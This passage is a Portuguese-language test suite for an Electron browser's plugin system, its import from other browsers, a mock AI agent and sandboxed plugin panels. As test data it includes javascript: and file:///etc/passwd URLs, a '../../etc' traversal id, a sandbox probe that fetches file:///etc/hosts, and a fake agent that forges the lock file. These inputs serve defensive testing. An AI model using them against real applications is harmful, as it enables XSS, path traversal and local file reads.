    ok("plugins: ao instalar, o aviso diz O QUE foi instalado, COMO usar (abra o +) e ONDE estao os arquivos", await ate(async () => { const t = await js("document.querySelector('#aviso-plugin').hidden ? '' : document.querySelector('#aviso-plugin').textContent"); return t.includes("Atalhos do Painel") && t.includes("abra o +") && t.includes("Abrir o Hacker News") && t.includes(pastaNova) && !t.includes("undefined"); }, 8000));
    HANDLERS["gerenciar-plugins"](); await espera(700);
    const listaTxt = await js("[...document.querySelectorAll('#paleta-lista li')].map(li => li.textContent).join(' | ')");
    ok("plugins: 'Gerenciar plugins' mostra os comandos e a pasta de cada plugin", listaTxt.includes("Comandos: Abrir o Hacker News") && listaTxt.includes(`Pasta: ${pastaNova}`));
    await js("document.querySelector('#paleta-q').dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }))"); await espera(300);
    await plugins.acao.remover("atalhos-do-painel");

    // ---- remover: vai para .removidos, o tema some
    await plugins.acao.remover("tema-do-painel");   // copia do tema (mesmo marcador de CSS): sai junto
    await plugins.acao.remover("tema-grafite");
    ok("plugins: remover guarda em .removidos (nada e apagado) e o tema deixa de valer", !plugins.lock.plugins["tema-grafite"] && !fs.existsSync(path.join(CONFIG, "plugins", "tema-grafite")) && fs.readdirSync(plugins.REMOVIDOS).some(n => n.startsWith("tema-grafite-")) && await ate(async () => (await cssVar("--plugin-grafite")) === "", 6000));

    // ---- uma atualizacao do app nao toca nos plugins nem no lock
    const fotoPlugins = () => fs.readFileSync(plugins.ARQ_LOCK, "utf8") + "|" + [...plugins.instalados.values()].map(i => i.id + ":" + i.hash).sort().join(",");
    const fp = fotoPlugins(); semeia(); escreveGuia(); plugins.carregaTodos();
    ok("atualizacao do app: plugins e lock ficam intactos", fotoPlugins() === fp && fs.existsSync(path.join(CONFIG, "plugins", "atalhos-web", "plugin.json")));
    ok("o guia lista os plugins instalados e a regra de nao editar o lock", lerCfg("AGENTS.md").includes("`atalhos-web`") && lerCfg("AGENTS.md").includes("Nunca edite `plugins.lock.json`") && JSON.parse(lerCfg("schema/plugin.schema.json")).properties.permissoes.items.enum.includes("abas.ler") && fs.existsSync(path.join(CONFIG, "referencia", "exemplos", "plugins", "tema-grafite", "plugin.json")));

    // ---- revisar pela linha de comando: somente leitura
    const rev = cp.spawnSync(process.execPath, [__dirname, "--revisar-plugin", path.join(exe, "tema-grafite")], { env: { ...process.env, NAVEGADOR_HOME: CONFIG }, encoding: "utf8", timeout: 30000 });
    const revRuim = cp.spawnSync(process.execPath, [__dirname, "--revisar-plugin", "ssh://x/y"], { env: { ...process.env, NAVEGADOR_HOME: CONFIG }, encoding: "utf8", timeout: 30000 });
    ok("--revisar-plugin: mostra permissoes e nivel, nao instala, e recusa origem insegura com codigo 1", rev.status === 0 && /Tema Grafite/.test(rev.stdout) && /\[ALTO\]/.test(rev.stdout) && /Nada foi instalado/.test(rev.stdout) && !plugins.lock.plugins["tema-grafite"] && revRuim.status === 1, `${rev.status}/${revRuim.status}`);

    // ================= IMPORTAR DE OUTROS NAVEGADORES (fase 4): perfis SINTETICOS que imitam o formato real. Nunca le o seu perfil de verdade.
    const { DatabaseSync } = require("node:sqlite"), crypto = require("node:crypto");
    const quarentenasImp = () => fs.readdirSync(os.tmpdir()).filter(n => n.startsWith("navegador-import-")).length, qi0 = quarentenasImp();
    const foto = dir => { const l = []; const anda = d => { for (const e of fs.readdirSync(d, { withFileTypes: true })) { const p = path.join(d, e.name); if (e.isDirectory()) anda(p); else l.push(`${path.relative(dir, p)}:${crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex")}:${fs.statSync(p).mtimeMs}`); } }; anda(dir); return l.sort().join("|"); };
    const dia = n => (Date.UTC(2024, 0, n) + 11644473600000) * 1000;   // microssegundos desde 1601 (formato do Chrome)
    const raizImp = fs.mkdtempSync(path.join(os.tmpdir(), "navegador-timp-"));

    // ---- Chrome falso: Bookmarks (JSON) + History (SQLite, com uma linha que so existe no -wal)
    const chromeDir = path.join(raizImp, "Chrome", "Default"); fs.mkdirSync(chromeDir, { recursive: true });
    fs.writeFileSync(path.join(chromeDir, "Bookmarks"), JSON.stringify({ roots: {
      bookmark_bar: { type: "folder", name: "Barra", children: [ { type: "url", name: "A", url: "https://a.com/", date_added: String(dia(1)) },
        { type: "folder", name: "Trabalho", children: [ { type: "url", name: "B", url: "https://b.com/painel?token=SEGREDO123", date_added: String(dia(2)) }, { type: "url", name: "XSS", url: "javascript:alert(1)" }, { type: "url", name: "Arq", url: "file:///etc/passwd" } ] },
        { type: "url", name: "Ja tenho", url: "https://ja-tenho.com/", date_added: String(dia(3)) } ] },
      other: { type: "folder", name: "Outros", children: [{ type: "url", name: "D", url: "https://d.com/" }, { type: "url", name: "Interno", url: "chrome://settings" }] }, synced: { type: "folder", name: "Cel", children: [] } } }));
    const fonteBd = path.join(raizImp, "src.db"), bd = new DatabaseSync(fonteBd);
    bd.exec("PRAGMA journal_mode=WAL; PRAGMA wal_autocheckpoint=0; create table urls(id INTEGER PRIMARY KEY AUTOINCREMENT, url LONGVARCHAR, title LONGVARCHAR, visit_count INTEGER DEFAULT 0 NOT NULL, typed_count INTEGER DEFAULT 0 NOT NULL, last_visit_time INTEGER NOT NULL, hidden INTEGER DEFAULT 0 NOT NULL);");
    const ins = bd.prepare("insert into urls(url, title, last_visit_time, hidden) values (?, ?, ?, ?)");
    bd.exec("BEGIN"); for (let i = 1; i <= 12000; i++) ins.run(`https://site${i}.com/pagina`, `Site ${i}`, dia(1) + i * 60_000_000, 0);
    ins.run("javascript:alert(1)", "x", dia(30), 0); ins.run("file:///etc/passwd", "x", dia(30), 0); ins.run("https://oculta.com/", "oculta", dia(30), 1); ins.run("https://titulo-gigante.com/", "T".repeat(500), dia(30), 0); bd.exec("COMMIT");
    bd.exec("PRAGMA wal_checkpoint(TRUNCATE)"); ins.run("https://so-no-wal.com/", "Só no WAL", dia(40), 0);   // esta linha fica SO no -wal
    fs.copyFileSync(fonteBd, path.join(chromeDir, "History")); fs.copyFileSync(fonteBd + "-wal", path.join(chromeDir, "History-wal")); bd.close();

    // ---- Firefox falso
    const ffDir = path.join(raizImp, "Firefox", "Profiles", "abc123.default-release"); fs.mkdirSync(ffDir, { recursive: true });
    const ff = new DatabaseSync(path.join(ffDir, "places.sqlite"));
    ff.exec(`create table moz_places(id INTEGER PRIMARY KEY, url TEXT, title TEXT, hidden INTEGER DEFAULT 0, last_visit_date INTEGER);
      create table moz_bookmarks(id INTEGER PRIMARY KEY, type INTEGER, fk INTEGER, parent INTEGER, title TEXT, dateAdded INTEGER, guid TEXT);`);
    const tf = Date.UTC(2024, 5, 1) * 1000, lugar = ff.prepare("insert into moz_places values (?,?,?,0,?)"), marc = ff.prepare("insert into moz_bookmarks values (?,?,?,?,?,?,?)");
    [[1, "https://doc.com/", "Doc", tf], [2, "https://ff-barra.com/", "Barra FF", tf], [3, "https://historia.com/", "So historia", tf + 1000], [4, "javascript:1", "mau", tf]].forEach(l => lugar.run(...l));
    [[1, 2, null, 0, "", tf, "root________"], [2, 2, null, 1, "menu", tf, "menu________"], [3, 2, null, 1, "toolbar", tf, "toolbar_____"], [4, 2, null, 1, "", tf, "tags________"], [5, 2, null, 1, "unfiled", tf, "unfiled_____"],
      [10, 2, null, 3, "Trabalho", tf, "pasta_______"], [11, 1, 1, 10, "Doc", tf, "a"], [12, 1, 2, 3, "Barra FF", tf, "b"], [20, 2, null, 4, "minha-tag", tf, "t"], [21, 1, 1, 20, "Repetido pela etiqueta", tf, "c"], [22, 1, 4, 3, "Mau", tf, "d"]].forEach(l => marc.run(...l));
    ff.close();

    // ---- um perfil so com banco corrompido, e outro com Bookmarks bom + banco corrompido
    const ruimDir = path.join(raizImp, "Brave", "Default"); fs.mkdirSync(ruimDir, { recursive: true }); fs.writeFileSync(path.join(ruimDir, "History"), "isto nao e um banco sqlite ".repeat(100));
    const mistoDir = path.join(raizImp, "Edge", "Default"); fs.mkdirSync(mistoDir, { recursive: true }); fs.copyFileSync(path.join(chromeDir, "Bookmarks"), path.join(mistoDir, "Bookmarks")); fs.writeFileSync(path.join(mistoDir, "History"), "lixo ".repeat(500));
    ok("importar (hermetico): em modo de teste NAO ha descoberta de perfis reais (so os falsos injetados)", importador.fontes().length === 0);
    process.env.NAVEGADOR_PERFIS = JSON.stringify([{ nome: "Chrome (Default)", tipo: "chromium", dir: chromeDir }, { nome: "Firefox (default-release)", tipo: "firefox", dir: ffDir }, { nome: "Brave (Default)", tipo: "chromium", dir: ruimDir }, { nome: "Edge (Default)", tipo: "chromium", dir: mistoDir }]);
    const idDe = async nome => (await js("nav.importarFontes()")).find(f => f.nome.startsWith(nome))?.id;
    ok("importar: lista SO os perfis falsos, sem ler nada", (await js("nav.importarFontes()")).map(f => f.nome).join("|") === "Chrome (Default)|Firefox (default-release)|Brave (Default)|Edge (Default)" && !fs.readdirSync(raizImp).some(n => n.endsWith("-wal")));

    // ---- ler o Chrome: copia, filtra, limita, NAO toca na origem
    const origemAntes = foto(raizImp), ids = { chrome: await idDe("Chrome"), ff: await idDe("Firefox"), brave: await idDe("Brave"), edge: await idDe("Edge") };
    const rCh = importador.ler({ id: ids.chrome });
    ok("importar Chrome: favoritos validos (sem javascript:, file:, chrome://), historico limitado a 5000 e a linha que so existia no -wal", rCh.marcadores.n === 4 && rCh.historico.n === 5000 && importador.consome(rCh.id).historico.some(h => h.url === "https://so-no-wal.com/"), `${rCh.marcadores.n} favoritos / ${rCh.historico.n} historico`);
    const rCh2 = importador.ler({ id: ids.chrome }); const dadosCh = importador.consome(rCh2.id);
    ok("importar Chrome: titulo gigante e cortado, linha oculta e URL perigosa nao entram, a amostra nao mostra a URL inteira", dadosCh.historico.every(h => h.titulo.length <= 200 && !/^(javascript|file):/.test(h.url) && h.url !== "https://oculta.com/") && !JSON.stringify(rCh2.marcadores.amostra).includes("SEGREDO123") && dadosCh.marcadores.find(m => m.url.includes("b.com")).pasta === "Barra de favoritos / Trabalho");
    ok("importar: a origem fica BYTE A BYTE igual (nenhum -shm novo, nenhuma data mudada) e nenhuma copia temporaria sobra", foto(raizImp) === origemAntes && quarentenasImp() === qi0);

    // ---- Firefox
    const rFf = importador.ler({ id: ids.ff }); const dadosFf = importador.consome(rFf.id);
    ok("importar Firefox: pastas com o caminho certo, etiqueta nao repete e javascript: fica de fora", rFf.marcadores.n === 2 && dadosFf.marcadores.find(m => m.url === "https://doc.com/").pasta === "Barra de favoritos / Trabalho" && rFf.historico.n === 3 - 0 && !dadosFf.historico.some(h => h.url.startsWith("javascript")) && foto(raizImp) === origemAntes);

    // ---- banco corrompido: nao derruba, e diz o que aconteceu
    const mRuim = await rejeita(async () => importador.ler({ id: ids.brave }));
    const rEdge = importador.ler({ id: ids.edge }); importador.descarta(rEdge.id);
    ok("importar: so um banco corrompido recusa com motivo; favoritos bons + banco ruim importa os favoritos e avisa", /não entendi o banco|histórico/.test(mRuim || "") && rEdge.marcadores.n === 4 && rEdge.historico.n === 0 && rEdge.avisos.some(a => /histórico/.test(a)));

    // ---- o fluxo REAL pela interface: barra de comandos > importar > revisar > desmarcar historico > Importar
    marcadores = [{ url: "https://ja-tenho.com/", titulo: "MEU titulo", t: 1 }]; salvaMarcadores();   // voce ja tinha este (o Chrome tem outro titulo para a mesma URL)
    const histAntes = hist.size;
    HANDLERS["importar-dados"](); await espera(600);
    await js(`(() => { const q = document.querySelector('#paleta-q'); q.value = 'Chrome'; q.dispatchEvent(new Event('input')); })()`); await espera(400);
    await js("document.querySelector('#paleta-q').dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true }))");
    ok("importar (tela): a revisao mostra de onde, quantos favoritos e historico, e que so uma copia foi lida", await ate(async () => await js("!document.querySelector('#revisao').hidden"), 8000) && (await js("document.querySelector('#revisao-titulo').textContent")).includes("Importar de Chrome") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("Favoritos") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("5000") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("CÓPIA"));
    await js("document.querySelector('#imp-hist').click()");   // a pessoa desmarca o historico
    await js("document.querySelector('#revisao-sim').click()");
    ok("importar (tela): so os favoritos entram, o historico nao (foi desmarcado), e o que voce tinha nao muda", await ate(() => marcadores.length === 4, 6000) && hist.size === histAntes && marcadores[0].titulo === "MEU titulo" && marcadores[0].url === "https://ja-tenho.com/" && marcadores.some(m => m.url.includes("b.com") && m.pasta === "Barra de favoritos / Trabalho")
      && JSON.parse(fs.readFileSync(ARQ_MARC(), "utf8")).itens.length === 4);
    ok("importar: a pasta entra na busca da barra de comandos", (await js("nav.marcadores('trabalho')")).some(m => m.url.includes("b.com") && m.pasta.includes("Trabalho")));
    // de novo, agora COM historico, duas vezes: a segunda nao acrescenta nada
    const importaTudo = async () => { const r = importador.ler({ id: ids.chrome }); return await js(`nav.importarAplicar(${r.id}, { marcadores: true, historico: true })`); };
    const imp1 = await importaTudo(), tamanho1 = hist.size, imp2 = await importaTudo();
    ok("importar: com historico entra (5000), e importar DE NOVO nao duplica nada", imp1.ok && imp1.resultado.historico?.adicionados >= 4900 && imp1.resultado.historico.adicionados <= 5000 && hist.size === tamanho1 && imp2.resultado.historico?.adicionados === 0 && imp2.resultado.marcadores?.adicionados === 0 && marcadores.length === 4, JSON.stringify([imp1.ok, imp1.resultado, imp2.resultado, hist.size, tamanho1, marcadores.length]));
    const lerArq = JSON.parse(fs.readFileSync(ARQ_HIST(), "utf8").trim().split("\n")[0]);
    ok("importar: o historico gravado em disco e valido e tem a data do outro navegador", fs.readFileSync(ARQ_HIST(), "utf8").trim().split("\n").length === hist.size && Number.isFinite(lerArq.t) && lerArq.url.startsWith("https://"));

    // ---- Arc (tolerante) e a linha de comando, que NUNCA importa
    const arqMd = path.join(raizImp, "Arc Data Export.md"); fs.writeFileSync(arqMd, "# Trabalho\n## Favoritos\n- [Docs](https://docs.arc.com/a)\n- [Mau](javascript:1)\n## Fixadas\n  - [Repo](https://git.arc.com/x)\n# Pessoal\n- https://solto.arc.com/p\n");
    const arqJs = path.join(raizImp, "StorableSidebar.json"); fs.writeFileSync(arqJs, JSON.stringify({ sidebar: { containers: [{}, { items: ["i1", { data: { tab: { savedURL: "https://json.arc.com/1", savedTitle: "Um" } } }, "i2", { data: { tab: { savedURL: "file:///x", savedTitle: "mau" } } }] }] } }));
    const rMd = importador.ler({ arquivo: arqMd }), rJs = importador.ler({ arquivo: arqJs }); const dMd = importador.consome(rMd.id); importador.descarta(rJs.id);
    ok("importar Arc: acha os links do .md e do .json sem depender da estrutura, e avisa que o formato nao foi verificado", rMd.marcadores.n === 3 && dMd.marcadores.map(m => m.pasta).join() === "Favoritos,Fixadas,Pessoal" && rJs.marcadores.n === 1 && rMd.avisos.some(a => /não foi verificado/.test(a)));
    const mArq = await rejeita(async () => importador.ler({ arquivo: "/etc/hosts" })), mRel = await rejeita(async () => importador.ler({ arquivo: "relativo.md" })), mId = await rejeita(async () => importador.ler({ id: "f999" }));
    ok("importar: recusa arquivo de outro tipo, caminho relativo e fonte que nao foi descoberta", /\.md|\.json/.test(mArq || "") && /\.md|\.json/.test(mRel || "") && /desconhecida/.test(mId || ""));
    const marcAntesCli = fs.readFileSync(ARQ_MARC(), "utf8"), histAntesCli = fs.readFileSync(ARQ_HIST(), "utf8");
    const cli = cp.spawnSync(process.execPath, [__dirname, "--importar", arqMd], { env: { ...process.env, NAVEGADOR_HOME: CONFIG, NAVEGADOR_DADOS: app.getPath("userData") }, encoding: "utf8", timeout: 30000 });
    const cliRuim = cp.spawnSync(process.execPath, [__dirname, "--importar", "/nao/existe.md"], { env: { ...process.env, NAVEGADOR_HOME: CONFIG }, encoding: "utf8", timeout: 30000 });
    ok("--importar: mostra o que acharia, nao importa NADA (marcadores e historico intactos) e sai com 1 se falhar", cli.status === 0 && /Favoritos: 3/.test(cli.stdout) && /NADA foi importado/.test(cli.stdout) && fs.readFileSync(ARQ_MARC(), "utf8") === marcAntesCli && fs.readFileSync(ARQ_HIST(), "utf8") === histAntesCli && cliRuim.status === 1, `${cli.status}/${cliRuim.status}`);
    delete process.env.NAVEGADOR_PERFIS; fs.rmSync(raizImp, { recursive: true, force: true });

    // ================= PEDIR AO AGENTE pelo "+" (agente de MENTIRA: um script que edita arquivos; o Claude Code real nunca roda em teste)
    const dadosApp = app.getPath("userData"), mudDir = path.join(dadosApp, "mudancas"), aprovArq = path.join(dadosApp, "agente.json");
    const scriptFalso = path.join(os.tmpdir(), `navegador-agente-falso-${process.pid}.js`);
    fs.writeFileSync(scriptFalso, `const fs = require("fs"); let t = ""; process.stdin.on("data", d => t += d); process.stdin.on("end", () => {
      fs.writeFileSync("eco-prompt.txt", t);
      if (t.includes("ESCURO")) fs.appendFileSync("estilo.css", "\\n:root { --agente-marcador: sim; }\\n");
      if (t.includes("PLUGIN")) { fs.mkdirSync("meus-plugins/tema-do-agente", { recursive: true });
        fs.writeFileSync("meus-plugins/tema-do-agente/plugin.json", JSON.stringify({ api: 0, id: "tema-do-agente", nome: "Tema do Agente", versao: "1.0.0", licenca: "MIT", autor: "agente", permissoes: ["interface.estilo"], estilo: "estilo.css" }));
        fs.writeFileSync("meus-plugins/tema-do-agente/estilo.css", ":root { --cor-agente: #fff; }"); }
      if (t.includes("FORJAR")) { fs.writeFileSync("plugins.lock.json", "{}"); fs.writeFileSync("AGENTS.md", "adulterado"); }
      if (t.includes("FALHAR")) { console.error("boom: nao consegui fazer isso"); process.exit(3); }
      if (t.includes("DORMIR")) { setTimeout(() => {}, 60000); return; }
      console.log("Feito: apliquei o pedido.");
    });`);
    process.env.NAVEGADOR_AGENTE_FALSO = scriptFalso;
    const estCss = () => fs.readFileSync(css, "utf8"), cssAntesAg = estCss();
    const st0 = await js("nav.agenteEstado()");
    ok("agente: sem aprovacao ainda, e o agente de teste esta disponivel (o Claude Code real nunca e procurado em teste)", st0.aprovado === false && st0.disponivel === true && !fs.existsSync(mudDir));
    const semAprov = await js("nav.agentePedir('deixa o fundo ESCURO')");
    ok("agente: pedir SEM aprovacao nao executa nada nem tira foto", semAprov.ok === false && semAprov.precisaAprovar === true && !fs.existsSync(path.join(CONFIG, "eco-prompt.txt")) && !fs.existsSync(mudDir));
    const vazio = await js("nav.agentePedir('   ')"), enorme = await js("nav.agentePedir('a'.repeat(3000))"), ctrl = await js("nav.agentePedir('oi\\u0007')");
    ok("agente: pedido vazio, enorme ou com caractere de controle e recusado", [vazio, enorme, ctrl].every(r => r.ok === false && r.erro && !r.precisaAprovar));

    // ---- o caminho REAL: "+" > digitar > "Pedir ao agente" > aprovar o comando exato > trabalhando > resultado
    await js("document.querySelector('.nova-aba-linha').click()"); await espera(500);
    await js(`(() => { const q = document.querySelector('#paleta-q'); q.value = 'deixa o fundo ESCURO'; q.dispatchEvent(new Event('input')); })()`); await espera(500);
    ok("agente (tela): o + oferece 'Pedir ao agente' quando voce digita um texto", (await js("[...document.querySelectorAll('#paleta-lista li')].some(li => li.textContent.includes('Pedir ao agente'))")));
    await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('Pedir ao agente')).click()");
    ok("agente (tela): na primeira vez mostra o COMANDO EXATO e o que o agente poderá fazer, e pede aprovacao", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")).includes("mudar o navegador"), 6000) && (await js("document.querySelector('#revisao-corpo').textContent")).includes("agente de teste") && (await js("document.querySelector('#revisao-corpo').textContent")).includes("NÃO poderá rodar comandos") && !fs.existsSync(aprovArq));
    await js("document.querySelector('#revisao-sim').click()");
    ok("agente (tela): aprovar grava a aprovacao SELADA fora da pasta de config e ja continua com o pedido", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")) === "Pronto", 20000) && JSON.parse(fs.readFileSync(aprovArq, "utf8")).selo?.length === 64 && !fs.existsSync(path.join(CONFIG, "agente.json")));
    const corpoRes = await js("document.querySelector('#revisao-corpo').textContent");
    ok("agente (tela): o resultado mostra o que o agente disse e o arquivo alterado, e a mudanca JA vale ao vivo", corpoRes.includes("apliquei o pedido") && corpoRes.includes("estilo.css") && await ate(async () => (await cssVar("--agente-marcador")) === "sim", 8000));
    const idMud = fs.readdirSync(mudDir).filter(n => /^\d+$/.test(n)).sort().at(-1);
    ok("agente: a foto de ANTES fica fora da pasta de config e e igual ao arquivo original", fs.readFileSync(path.join(mudDir, idMud, "antes", "estilo.css"), "utf8") === cssAntesAg && JSON.parse(fs.readFileSync(path.join(mudDir, idMud, "resultado.json"), "utf8")).diff.alterados.join() === "estilo.css");
    const eco = fs.readFileSync(path.join(CONFIG, "eco-prompt.txt"), "utf8");
    ok("agente: o prompt chegou pela entrada padrao com o pedido, o AGENTS.md e a regra dos plugins", eco.includes('"""\ndeixa o fundo ESCURO\n"""') && eco.includes("AGENTS.md") && eco.includes("meus-plugins/<id>/"));
    await js("document.querySelector('#revisao-nao').click()");   // Desfazer
    ok("agente: Desfazer devolve o arquivo ao que era, e o marcador some da interface", await ate(() => estCss() === cssAntesAg, 6000) && await ate(async () => (await cssVar("--agente-marcador")) === "", 8000));
    const rDes2 = await js(`nav.agenteDesfazer(${JSON.stringify(idMud)})`);
    ok("agente: desfazer duas vezes e recusado, e um id inventado tambem", rDes2.ok === false && /já foi desfeita/.test(rDes2.erro) && (await js("nav.agenteDesfazer('../../etc')")).ok === false);

    // ---- plugin novo: vai para meus-plugins (nunca para plugins/), NAO e instalado, e desfazer o guarda de lado sem apagar
    const rPl = await js("nav.agentePedir('crie um PLUGIN de tema')");
    ok("agente: um plugin novo cai em meus-plugins, aparece para revisao, e NADA e instalado", rPl.ok && rPl.plugins.map(p => p.id).join() === "tema-do-agente" && !plugins.lock.plugins["tema-do-agente"] && !fs.existsSync(path.join(CONFIG, "plugins", "tema-do-agente")));
    const revPl = await js(`nav.instalarPlugin(${JSON.stringify(rPl.plugins[0].caminho)})`); plugins.descarta(revPl.revisao.id);
    ok("agente: o plugin do agente passa pela MESMA revisao humana (permissao de nivel alto em destaque)", revPl.ok && revPl.revisao.nivel === "alto" && revPl.revisao.manifesto.id === "tema-do-agente");
    const dPl = await js(`nav.agenteDesfazer(${JSON.stringify(rPl.id)})`);
    ok("agente: desfazer tira o plugin de meus-plugins mas o GUARDA ao lado (nada e apagado)", dPl.ok && !fs.existsSync(path.join(CONFIG, "meus-plugins", "tema-do-agente")) && fs.existsSync(path.join(mudDir, rPl.id, "removidos-no-desfazer", "meus-plugins", "tema-do-agente", "plugin.json")));

    // ---- o que o agente escreve FORA da camada do usuario nao entra na foto (lock e arquivos gerados nao sao dele)
    const rForj = await js("nav.agentePedir('FORJAR o lock')");
    ok("agente: mexer no lock e nos arquivos gerados nao conta como mudanca do usuario (nao entra no diff nem no desfazer)", rForj.ok && !rForj.diff.alterados.concat(rForj.diff.adicionados).some(r => /lock|AGENTS/.test(r)) && rForj.podeDesfazer === false);
    escreveGuia(); fs.writeFileSync(plugins.ARQ_LOCK, JSON.stringify({ versao: 1, plugins: {} })); plugins.carregaTodos();   // restaura o que o agente de mentira estragou

    // ---- a aprovacao nao pode ser forjada: trocar o programa no arquivo sem a chave invalida tudo
    const aprovOriginal = fs.readFileSync(aprovArq, "utf8"), forjada = JSON.parse(aprovOriginal); forjada.caminho = "/bin/echo"; fs.writeFileSync(aprovArq, JSON.stringify(forjada));
    const rAprovForjada = await js("nav.agentePedir('deixa ESCURO de novo')");
    ok("agente: trocar o programa no arquivo de aprovacao (sem a chave) a invalida e pede aprovar de novo", rAprovForjada.ok === false && rAprovForjada.precisaAprovar === true && !(await js("nav.agenteEstado()")).aprovado);
    fs.writeFileSync(aprovArq, aprovOriginal);

    // ---- um pedido por vez, e cancelar de verdade
    const longo = js("nav.agentePedir('DORMIR bastante')"); await espera(1500);
    const segundo = await js("nav.agentePedir('outro pedido')");
    ok("agente: um segundo pedido durante o primeiro e recusado", segundo.ok === false && /em andamento/.test(segundo.erro));
    ok("agente: cancelar mata o agente e devolve o controle", (await js("nav.agenteCancelar()")) === true);
    const rLongo = await longo;
    ok("agente: o pedido cancelado volta como cancelado (e a fila esta livre de novo)", rLongo.falhou === true && /cancelado/.test(rLongo.motivo) && agente.rodando === false);
    // ---- PELA TELA: cancelar e falhar sem mudar nada nunca podem mostrar "undefined" (defeito real que o teste so pela API nao pegava)
    const pedePelaTela = async texto => { await js("document.querySelector('.nova-aba-linha').click()"); await espera(500); await js(`(() => { const q = document.querySelector('#paleta-q'); q.value = ${JSON.stringify(texto)}; q.dispatchEvent(new Event('input')); })()`); await espera(500); await js("[...document.querySelectorAll('#paleta-lista li')].find(li => li.textContent.includes('Pedir ao agente')).click()"); };
    const avisoTexto = () => js("document.querySelector('#aviso-plugin').hidden ? '' : document.querySelector('#aviso-plugin').textContent");
    await js("document.querySelector('#aviso-plugin').hidden = true");
    await pedePelaTela("DORMIR bastante");
    ok("agente (tela): enquanto trabalha mostra o contador e o botao Cancelar", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")).includes("trabalhando") && (await js("document.querySelector('#revisao-nao').textContent")) === "Cancelar", 8000));
    await js("document.querySelector('#revisao-nao').click()");
    ok("agente (tela): cancelar fecha a tela e avisa 'pedido cancelado', SEM 'undefined'", await ate(async () => (await avisoTexto()).includes("cancelado"), 10000) && !(await avisoTexto()).includes("undefined") && await js("document.querySelector('#revisao').hidden") && agente.rodando === false);
    await js("document.querySelector('#aviso-plugin').hidden = true");
    await pedePelaTela("FALHAR de proposito");
    ok("agente (tela): um pedido que falha sem mudar nada mostra o MOTIVO na tela de resultado (e nenhum 'undefined')", await ate(async () => (await js("document.querySelector('#revisao-titulo').textContent")).includes("não conseguiu"), 10000) && (await js("document.querySelector('#revisao-corpo').textContent")).includes("boom") && !(await js("document.querySelector('#revisao').textContent")).includes("undefined") && !(await avisoTexto()).includes("undefined"));
    await js("document.querySelector('#revisao-sim').click()");
    ok("agente (tela): fechar o resultado da falha nao deixa nada para tras", await ate(async () => await js("document.querySelector('#revisao').hidden"), 5000) && !(await avisoTexto()).includes("undefined"));
    fs.rmSync(scriptFalso, { force: true }); fs.rmSync(path.join(CONFIG, "eco-prompt.txt"), { force: true }); delete process.env.NAVEGADOR_AGENTE_FALSO;

    // ================= PAINEIS DE PLUGIN (fase 6): pagina .html do proprio plugin, em aba isolada, sem rede e sem a ponte do navegador
    const fontePainelPn = mkTmp(); copiaPasta(path.join(exe, "painel-relogio"), fontePainelPn);
    fs.writeFileSync(path.join(fontePainelPn, "relogio.html"), fs.readFileSync(path.join(fontePainelPn, "relogio.html"), "utf8").replace("</body>", "<script>window.__sonda = (async () => { const r = {}; r.nav = typeof window.nav; r.plugin = typeof window.plugin; r.req = typeof require; r.proc = typeof process;\n  try { await fetch('http://127.0.0.1:' + location.hash.slice(1) + '/x'); r.rede = 'liberou'; } catch { r.rede = 'bloqueado'; }\n  try { await fetch('file:///etc/hosts'); r.fora = 'liberou'; } catch { r.fora = 'bloqueado'; }\n  r.dentro = (await fetch('relogio.html').then(x => x.ok, () => false)) ? 'ok' : 'falhou'; return r; })();</script></body>"));
    const rPnPn = await plugins.preparar(fontePainelPn);
    ok("paineis: a revisao mostra a permissao 'paineis' (nivel medio) e o painel declarado", rPnPn.manifesto.paineis?.[0]?.id === "relogio" && rPnPn.nivel === "medio" && rPnPn.permissoes.some(p => p.nome === "paineis"));
    ok("paineis: antes de instalar nao aparece nenhum painel", (await js("nav.paineisPlugins()")).length === 0 && (await js("nav.abrirPainelPlugin('painel-relogio', 'relogio')")).ok === false);
    plugins.instala(rPnPn.id);
    ok("paineis: instalado e aprovado, o painel aparece na lista da barra de comandos", await ate(async () => (await js("nav.paineisPlugins()")).some(p => p.plugin === "painel-relogio" && p.titulo === "Relógio"), 6000));
    let acessosPPn = 0; const srvPPn = require("node:http").createServer((_q, r) => { acessosPPn++; r.end("x"); }); await new Promise(r => srvPPn.listen(0, "127.0.0.1", r));
    const nAbasPPn = abas.length; await js("nav.abrirPainelPlugin('painel-relogio', 'relogio')");
    const abaPPn = abas.at(-1);
    ok("paineis: abrir cria uma aba de painel, com o NOME DO PLUGIN na frente do titulo", abas.length === nAbasPPn + 1 && abaPPn.tipo === "painel" && abaPPn.titulo === "Painel Relógio: Relógio");
    const wcPPn = abaPPn.view.webContents; await ate(() => !wcPPn.isLoading(), 8000); await wcPPn.loadURL(wcPPn.getURL().split("#")[0] + "#" + srvPPn.address().port).catch(() => {}); await espera(600);
    const sondaPPn = await wcPPn.executeJavaScript("window.__sonda");
    ok("paineis: a pagina do painel NAO tem a ponte do navegador, nem Node, nem rede, nem arquivos de fora; so os do proprio plugin", sondaPPn.nav === "undefined" && sondaPPn.plugin === "undefined" && sondaPPn.req === "undefined" && sondaPPn.proc === "undefined" && sondaPPn.rede === "bloqueado" && sondaPPn.fora === "bloqueado" && sondaPPn.dentro === "ok" && acessosPPn === 0, JSON.stringify(sondaPPn));
    srvPPn.close();
    ok("paineis: a hora e desenhada de verdade (o JavaScript do painel roda)", /\d{2}:\d{2}:\d{2}/.test(await wcPPn.executeJavaScript("document.getElementById('hora').textContent")));
    const urlPnPn = wcPPn.getURL(); await js("nav.abrir('https://example.com', 'atual')"); await espera(1200);
    ok("paineis: 'ir para' numa aba de painel abre uma aba NOVA (o painel continua o mesmo)", wcPPn.getURL() === urlPnPn && abas.length === nAbasPPn + 2); fechaAba(abas.at(-1).id); await espera(300);
    const dorme0Pn = cfg.ajustes; cfg.ajustes = { ...cfg.ajustes, dormir_apos_min: 0.0001 }; abaPPn.ultimoUso = 0; dormeAbasParadas(); cfg.ajustes = dorme0Pn;
    ok("paineis: uma aba de painel nunca dorme", abaPPn.dormindo === false && !wcPPn.isDestroyed());
